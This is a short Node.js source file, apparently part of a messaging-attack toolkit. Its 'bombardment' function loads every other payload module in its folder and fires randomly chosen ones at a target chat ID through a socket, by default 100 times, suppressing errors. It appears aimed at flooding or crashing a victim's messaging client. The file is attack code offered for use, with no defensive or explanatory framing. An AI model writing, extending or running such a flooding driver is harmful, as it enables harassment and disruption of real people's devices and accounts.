// bombardment - rapid mix of all payloads, total chaos
const fs = require('fs'), path = require('path');
const payloads = fs.readdirSync(path.join(__dirname, './')).filter(f => f !== 'bombardment.js').map(p => require(path.join(__dirname, p)));
const pick = a => a[Math.floor(Math.random() * a.length)];
module.exports = async function bombardment(sock, jid, n = 100) {
  let sent = 0;
  for (let i = 0; i < n; i++) {
    const p = pick(payloads), fn = p.default || p;
    try { const { sent: s } = await fn(sock, jid); sent += s; } catch {}
  }
  return { sent };
};
